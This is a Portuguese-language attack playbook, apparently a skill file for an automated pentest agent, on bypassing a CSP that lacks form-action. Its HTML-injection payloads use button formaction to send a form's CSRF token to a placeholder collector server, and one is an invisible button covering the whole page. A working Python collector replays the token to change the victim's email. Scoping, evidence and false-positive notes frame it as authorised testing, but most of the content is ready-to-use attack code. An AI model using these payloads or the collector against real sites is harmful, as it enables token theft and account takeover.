---
title: XSS — Bypass de CSP via form-action ausente
tags: [xss, csp, form-action, csrf, exfiltracao, formaction, sem-javascript]
upstream: xss-skills-material/Bypass de CSP com Form Action Ausente.md
---

# XSS — bypass de CSP via `form-action` ausente

> Técnica que dispensa JavaScript: com HTML injection e CSP sem `form-action`,
> um `<button formaction>` exfiltra o CSRF token e permite re-submeter a ação.
> Passa por `script-src 'none'`, `connect-src 'self'` e `img-src 'self'`.

## Quando usar

- Há **HTML injection** (não precisa de execução de script).
- A página tem CSP rígida (`script-src 'self'`, `default-src 'self'`, etc.).
- Existe formulário com ação sensível protegida por CSRF token.

## 1. Pré-condição que quase todos esquecem

`form-action` **não herda** de `default-src`. Se não está declarada, é
equivalente a `form-action *`: qualquer `<form>`/`<button formaction>` pode
submeter para qualquer domínio.

```bash
curl -skI "https://ALVO/" | grep -i content-security-policy
# se não houver "form-action", o vetor está aberto
```

## 2. Cadeia do ataque

```
1. Injetar <button formaction="https://SEU-SERVIDOR/coleta" formmethod="get">
2. Vítima clica no botão
3. O formulário pai é submetido (GET) para seu servidor
4. Todos os campos do form vão na query string: ?csrf=TOKEN&email=...
5. Seu servidor lê o token e re-submete a ação real
```

O passo 5 é o que transforma "vazamento de token" em impacto (troca de e-mail,
senha, etc.).

## 3. Payload por contexto

**Dentro de `value` de `<input>`:**

```html
foo@bar.com"><button formaction="https://SEU-SERVIDOR/coleta" formmethod="get" type="submit">Clique aqui</button>
```

**Entre tags (texto HTML):**

```html
<button formaction="https://SEU-SERVIDOR/coleta" formmethod="get" type="submit">Clique aqui</button>
```

**Dentro de `<textarea>`:**

```html
</textarea><button formaction="https://SEU-SERVIDOR/coleta" formmethod="get">X</button><textarea>
```

**Sem formulário pai (injetar form completo):**

```html
</p><form action="https://SEU-SERVIDOR/coleta" method="get"><button type="submit">Clique aqui</button></form><p>
```

**Associar a um form existente por `id` (HTML5):**

```html
<button form="changeEmailForm" formaction="https://SEU-SERVIDOR/coleta" formmethod="get">Atualizar</button>
```

**Botão invisível cobrindo a página (clique em qualquer lugar):**

```html
<button formaction="https://SEU-SERVIDOR/coleta" formmethod="get" type="submit" style="position:fixed;top:0;left:0;width:100%;height:100%;opacity:0;z-index:9999">.</button>
```

## 4. Atributos de exfiltração

| Atributo | Efeito |
|---|---|
| `formmethod="get"` | dados na query string (fácil de ler) |
| `formmethod="post"` | dados no corpo (mais discreto) |
| `formenctype="text/plain"` | corpo sem URL-encoding, fácil de parsear |
| `formnovalidate` | ignora validação HTML5 que impediria o envio |
| `formtarget="_blank"` | abre em nova aba, menos suspeito |

Combinação:

```html
<button formaction="https://SEU-SERVIDOR/coleta" formmethod="get" formnovalidate formtarget="_blank" type="submit">Salvar</button>
```

## 5. Coletor mínimo

Um servidor que registra a query e re-submete a ação. Exemplo compacto em
Python (stdlib), para rodar no host do operador:

```python
from http.server import BaseHTTPRequestHandler, HTTPServer
from urllib.parse import urlparse, parse_qs
import urllib.request, urllib.parse

TARGET = "https://ALVO/my-account/change-email"   # ação real
NEW_EMAIL = "attacker@exemplo.test"

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        q = parse_qs(urlparse(self.path).query)
        token = (q.get("csrf") or q.get("_token") or [""])[0]
        body = urllib.parse.urlencode({"csrf": token, "email": NEW_EMAIL}).encode()
        req = urllib.request.Request(TARGET, data=body, method="POST",
                                     headers={"Content-Type": "application/x-www-form-urlencoded"})
        try:
            urllib.request.urlopen(req, timeout=10)
        except Exception as e:
            print("falha ao re-submeter:", e)
        self.send_response(200); self.end_headers(); self.wfile.write(b"ok")

HTTPServer(("0.0.0.0", 8000), H).serve_forever()
```

> O coletor é do **operador**: o agente não alcança hosts fora do escopo. Passe
> a URL do coletor via `--allow-host` se for usá-la em `http_request`, ou
> execute a etapa de re-submissão manualmente.

## Evidência mínima (`record_finding`)

- `evidence`: HTML renderizado com o `<button formaction>` injetado + o header
  CSP mostrando ausência de `form-action`.
- `control_evidence`: o mesmo formulário sem injeção (mostrando o token no
  form legítimo).
- `impact`: qual ação foi executada (troca de e-mail/senha) na conta de teste.
- Declare que **exige interação** (clique) da vítima.

## Cobertura (`record_coverage`)

- `csp-form-action` — diretiva ausente?
- `injecao-html` — HTML injection confirmada no contexto do formulário?
- `exfiltracao-token` — token chegou ao coletor?
- `re-submissao` — ação sensível executada com o token?

## Falsos positivos e kill signals

- CSP **com** `form-action 'self'` ou `'none'` → vetor fechado.
- Injeção de HTML não permite `<button>`/`<form>` (allowlist restritiva).
- Formulário sem campos sensíveis (nada a exfiltrar).
- Ação protegida por re-autenticação/step-up além do CSRF token.
- Token de uso único já consumido pela submissão de exfiltração: a
  re-submissão falha; registre o vazamento como impacto parcial.

## Orçamento e parada

- É uma cadeia de 3–4 passos; não a trate como "só mais um payload".
- Se `form-action` existe, pare e volte para `xss-csp-bypass`.
- Confirme o impacto na conta de teste antes de reportar; token exfiltrado sem
  re-submissão é achado de severidade menor.
